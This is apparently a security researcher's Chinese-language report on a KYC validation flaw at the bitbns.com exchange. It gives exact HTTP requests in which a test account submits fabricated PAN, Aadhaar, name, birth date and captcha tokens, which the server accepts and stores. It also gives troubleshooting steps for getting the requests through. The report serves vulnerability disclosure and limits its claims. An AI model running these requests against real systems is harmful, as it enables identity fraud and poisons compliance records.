# bitbns.com /order/addPanDetails/ + /order/addEyeDetails/：KYC 身份字段零真实性校验

## 0. 结论与边界（先读这段，避免写过头）

- **命中面**：一个零 KYC 自有账号对 `POST /order/addPanDetails/` 与 `POST /order/addEyeDetails/` 各发 1 次，服务端不做任何真实性校验——`captcha`、`PANCookieID`、`PANPopServletKey` 全为自造值（当时真实 captcha 会话根本拿不到，见 §3），仍直接返回 `Successfully added`。随后 `getSubmittedDetails` 原样回吐自造身份四字段 `pan / dob / name / aadhar`，且 `isLoggedIn` 的 `process_done` 由 `-11` 推进到 `-7`（稳定保持）——**状态机真实消费了这次写入**，不只是「返回成功但没落库」。
- **未穿透的部分（务必一起复述）**：`kyc_status` 仍 `REJECTED`、`kyc_level` 仍 `0`、`kyc_flag` 仍 `-7`；`POST /order/getStatus/` 与基线**逐字节相同**（`kyc_stage=0, rekyc_status=0`）；`POST /order/withdrawPeerUSDT/` 仍返回 67B `REF#125`。→ 资质门未被越过，资金下发链路仍阻塞。
  - 本条等价于：**KYC 资料可由客户端任意伪造、写入服务端 KYC 记录并计入 KYC 进度位**；**不等于**「KYC 已通过 / 可提现」。
- **与同站另一条 KYC 写面的区别**（避免混淆、不要互相替代）：
  - `/order/uploadKYCDocumentsdetails/`（另条，只写 doc-id 外键，**不推进任何 KYC 状态**，`process_done` 保持 -11）；
  - 本条：写**身份字段本体**（PAN/姓名/生日/Aadhaar）+ `/order/upload/` 图床，`process_done` 真实前进 4 级。
  - 两者是同一 KYC 链路上不同的门/不同的段，结论不同，不能拿一条覆盖另一条。

## 1. 前置条件（缺一不可）

| 项 | 要求 |
|---|---|
| 账号 | **自有**零 KYC 账号（基线 `process_done=-11`、`phone_verified=0`、`video_kyc=0`、`kyc_status=REJECTED`、`kyc_level=0`） |
| 会话 | cookie 三件套**同源**：`_csrf` / `XSRF-TOKEN` / `session-new-memcache` |
| 请求头 | `xsrf-token` = `XSRF-TOKEN` 的 cookie 值；`X-CSRF-Token` = `_csrf` 的 cookie 值 |
| 信道 | 必须**直连**：`requests` 用 `trust_env=False`，`curl` 用 `--noproxy '*'`（平台 mitmproxy 对该站 CONNECT 恒 502） |
| 节奏 | 串行 ≥1.6s，不并发；单轮总量约 26 发；只碰自有账号 |
| 数据 | 全部身份数据自造，禁用真实自然人证件；本条目使用 `BXKPM1234C` / `Test User Alpha` / `1990-01-01` / `146083999999` |

## 2. 基线（必做，后续所有判据都是 diff）

```
GET /order/isLoggedIn/ HTTP/1.1
Host: bitbns.com
Accept: application/json, text/plain, */*
Cookie: _csrf=<..>; XSRF-TOKEN=<..>; session-new-memcache=<..>
```
```
200 len=124 md5=fe945ecabfbc5a91492ce8ee24410201
[{"status":1,"phone_verified":0,"video_kyc":0,"process_done":-11,"login_id":<LOGIN_ID>}]
```

```
GET /order/getSubmittedDetails/
```
```
200 len=312
data: kyc_status=REJECTED, kyc_level=0, kyc_flag=-7，且**不含** pan / dob / name / aadhar 字段
```
> 这里必须记下三样东西：① `process_done` 基线；② `getSubmittedDetails` 的**字节长度**；③ 四字段是否已存在。没有基线就没有决定性 diff。

## 3. 写面挂载确认（可选但推荐）

```
OPTIONS /order/addPanDetails/            → 200 len=4  Allow: POST
OPTIONS /order/addEyeDetails/            → 200 len=4  Allow: POST
OPTIONS /order/upload/                   → 200 len=4  Allow: POST
OPTIONS /order/submitAndIDUser/          → 200 len=4  Allow: POST
OPTIONS /order/submitRefNumberIPL/       → 200 len=4  Allow: POST
OPTIONS /order/submitRefPremium/         → 200 len=4  Allow: POST
OPTIONS /order/submitBankMessagesSecure/ → 200 len=8  Allow: GET,HEAD   ← 非写面，别打
```
> `Allow: POST` 才说明 handler 真挂载；`GET,HEAD` 的端点不要当写面浪费配额。

## 4. 关键前提：真实 captcha 会话拿不到，以及这为什么不阻塞验证

```
GET /startPan/  → HTTP 502 len=864
CF error 502 origin_bad_gateway, retry_after=60（两次均同）
```
→ 无法取得真实 `captcha` / `PANCookieID` / `PANPopServletKey`。
**这恰恰是验证的入口**：接下来故意发**全假**的 captcha 与两个 PAN 会话票据。若服务端做了真实性校验，必然会拒；实际受理 → 零校验成立。

## 5. 写请求（复现主体）

### 5.1 伪造 PAN / 姓名 / 生日

```
POST /order/addPanDetails/ HTTP/1.1
Host: bitbns.com
Content-Type: application/x-www-form-urlencoded
X-CSRF-Token: <_csrf cookie 值>
xsrf-token: <XSRF-TOKEN cookie 值>
Cookie: _csrf=<..>; XSRF-TOKEN=<..>; session-new-memcache=<..>

pan=BXKPM1234C&name=Test+User+Alpha&dob=1990-01-01&captcha=123456&PANCookieID=probe146083&PANPopServletKey=probe146083
```
```
200 len=41 md5=8370abf5b92956cafb3d839558952b65
[{"status":1,"msg":"Successfully added"}]
```
> 判读：`captcha=123456` 与两个 `probe146083` 都是凭空捏的，且**从未有过对应的 captcha 会话**——服务端照样受理。这就是「客户端自证身份」的直接证据。

### 5.2 证件图床（任意最小 JPEG 无条件接收）

```
POST /order/upload/ HTTP/1.1
Content-Type: multipart/form-data

files:
  eyeFront = eyeFront.jpg   (327B，内容仅 ffd8ffe0 … ff d9 的最小 JPEG)
  eyeBack  = eyeBack.jpg    (同上，同一份字节)
```
```
200 len=49 md5=4a5c53bbf4eef9e2fcb07666eefbc692
[{"status":1,"msg":"File uploaded successfully"}]
```
> 327B 无内容的 JPEG 即「上传成功」，说明图床层同样不做证件真实性/内容校验。

### 5.3 伪造 Aadhaar（★ 注意字段契约）

```
POST /order/addEyeDetails/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded
X-CSRF-Token: <_csrf cookie 值>
xsrf-token: <XSRF-TOKEN cookie 值>
Cookie: _csrf=<..>; XSRF-TOKEN=<..>; session-new-memcache=<..>

card=146083999999&name=Test+User+Alpha
```
```
200 len=41 md5=8370abf5b92956cafb3d839558952b65
[{"status":1,"msg":"Successfully added"}]
```
> **真实契约是 `card=<adharId>&name=`**，不是 `{name, adharId}`、也不是 `aadhar=`。字段名写错会得到假阴性（服务端只说失败，不会提示字段名）。
> 12 位自造数字（`146083999999`）直接受理：无 Verhoeff 校验、无格式校验、无真实性核验。

### 5.4 旁证：`submitAndIDUser` 的自造 ID

```
POST /order/submitAndIDUser/  body=and_id=probe1460830000000000
→ 200 len=67 {"status":1,"data":[],"msg":"Successfully added","code":"REF#13"}
```
> 同样「Successfully added」但带 `REF#13`，说明该端点另有一段业务闸（不要把 `REF#13` 当作写入成功的证据）。

## 6. 决定性判据：写入真的落库 + 状态机真的前进

```
GET /order/getSubmittedDetails/
```
```
200 len=399 md5=7aff063889280241f3a7cf9d587b4357      ← 基线 312B
新增："pan":"BXKPM1234C","dob":"1990-01-01","name":"Test User Alpha","aadhar":"146083999999"
```
- 长度 `312 → 399`，增量与四字段 JSON 串长严格对应，且值与提交值 **1:1 逐字节相同**（服务端没有归一化/脱敏/替换）。
- 排除缓存伪影：响应头 `cf-cache-status` 为回源态（`validate`），不是 `HIT`。若看到 `HIT`，本判据无效，须换 path 变体/加 cachebuster 重取。

```
GET /order/isLoggedIn/
```
```
200 len=123 md5=3df3932ed8de3cf021f0a51ea03e5b21      ← 基线 124B / process_done=-11
{"status":1,"phone_verified":0,"video_kyc":0,"process_done":-7,"login_id":<LOGIN_ID>}
```
- `process_done`：`-11 → -7`，**前进 4 级且稳定保持**（非抖动）。这证明写入被 KYC 状态机消费，而不是「只回了个 Success」。

## 7. 反向判据：资质门没有被越过（必须一起验证）

| 读取点 | 写后结果 | 结论 |
|---|---|---|
| `getSubmittedDetails` | `kyc_status=REJECTED`、`kyc_level=0`、`kyc_flag=-7` | 资质判定层未变 |
| `POST /order/getStatus/`（空 body） | `200 len=74 md5=12aff503b04d9aee562a0789b244c774` `{"status":1,"kyc_stage":0,"rekyc_status":0,"trials_allowed":5,"value":1}` | 与基线**逐字节相同**，`kyc_stage` 未动 |
| `POST /order/withdrawPeerUSDT/` `amount=1000&OTP=000000&rate=80` | `200 len=67 {"status":0,"msg":"Oops ! Something went wrong","code":"REF#125"}` | 与历史同码同长 → 提现资质门仍阻塞 |

## 8. 判据汇总（三条同时成立才叫命中）

1. `addPanDetails` / `addEyeDetails` 均 `200` 且 body 恰为 41B `{"status":1,"msg":"Successfully added"}`，**且提交的 captcha / PAN 会话票据是自造值**（这一点本身就是零真实性校验的核心证据）；
2. `getSubmittedDetails` 相对基线**稳定增长**，新增字段值与提交值 1:1 相同，且 `cf-cache-status` 非 `HIT`；
3. `isLoggedIn` 的 `process_done` 相对基线**前进并稳定保持**（本次 `-11 → -7`）。

**证伪条件**：换另一组自造 PAN / 姓名 / 生日 / Aadhaar 复投后 `getSubmittedDetails` 不再回吐新值，或 `process_done` 回落基线 → 本结论不成立（可能是幂等去重、账号已被审核锁定、或该端点已加校验）。

## 9. 影响界定（不要写过头）

- **成立**：KYC 身份资料（PAN、姓名、出生日期、Aadhaar 号、证件照）可由客户端任意伪造并持久化进服务端 KYC 记录，且计入 KYC 进度位（`process_done` 推进）。
  → 直接后果：① KYC 审核员看到的是攻击者编造的身份，人工审核被「喂假料」污染；② 案件/工单系统里的 KYC 资料不可信，事后追责链路失效；③ 若下游还有按 `process_done` 分段放行的动作（费率档、额度档、某些功能开关），会被这 4 级推进实际解锁一部分；④ 同一账号可反复覆盖写入（无不可变/无签名），形成「身份漂移」，对合规留痕是硬伤。
- **不成立**（本轮已严格证否）：`kyc_status` / `kyc_level` 未变、`kyc_stage` 未变、提现仍 `REF#125`。
  → 因此**不能**宣称「绕过 KYC 提现」「KYC 自授通过」。`REF#125` 仍为该目标的终局阻塞点，资金下发链路未被打通。

## 10. 失败原因排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 502 / TLS 中断 / 空响应 | 走了平台 mitm 代理 | `requests(trust_env=False)`；`curl --noproxy '*'` |
| `REF#100` / `Not Logged in` | 三 cookie 不同源或过期 | 重新 `GET /order/isLoggedIn/` 整套取 cookie，再顺手更新 `xsrf-token` |
| 401 / CSRF 类失败 | 忘了带 `X-CSRF-Token` / `xsrf-token`，或值与 cookie 不配对 | 头值必须等于同名 cookie 当前值（该站 cookie 会轮换） |
| `addEyeDetails` 返回失败 | 字段名写错（用了 `aadhar=` / `adharId=` / JSON） | 正确契约是 `card=<adharId>&name=<name>` |
| `addPanDetails` 返回失败 | `dob` 格式不是 `YYYY-MM-DD` | 用 `1990-01-01` 这种标准格式 |
| 写入成功但 `getSubmittedDetails` 长度不变 | 撞上 Cloudflare 缓存（`cf-cache-status: HIT`） | 看响应头；非 HIT 才作数 |
| `process_done` 不动 | 账号此前已写过（幂等）、或拿到的不是零 KYC 基线 | 先记基线；必要时换另一个自有零 KYC 账号 |
| 429 / `X-Ratelimit` | 并发或间隔太短 | 串行 ≥1.6s，单轮 ≤ 30 发 |

## 11. 复现工程要点

- 会话与 CSRF 吸收：复用同站历史脚本的 `absorb()` 套路——每次请求后吸收 `Set-Cookie` 中轮换的 `XSRF-TOKEN` / `_csrf`，再同步到 `xsrf-token` / `X-CSRF-Token` 头；否则第二发即失败。
- 信道：`python3 requests` + `trust_env=False`（等价 `--noproxy '*'`），逐发记录 `status / len / md5 / 耗时`，写入 `phase1.json / phase2.json / gate.json / phase3.json / diff1.json`。
- 发包预算：整轮 26 发、串行 1.6s、无并发；只碰自有账号，不触他人数据。
- 判定顺序固定：**基线 → 挂载确认 → 假 captcha 写入 → 读回 diff → 状态位 diff → 资质门反证**。跳过任一步都会得到不可辩护的结论。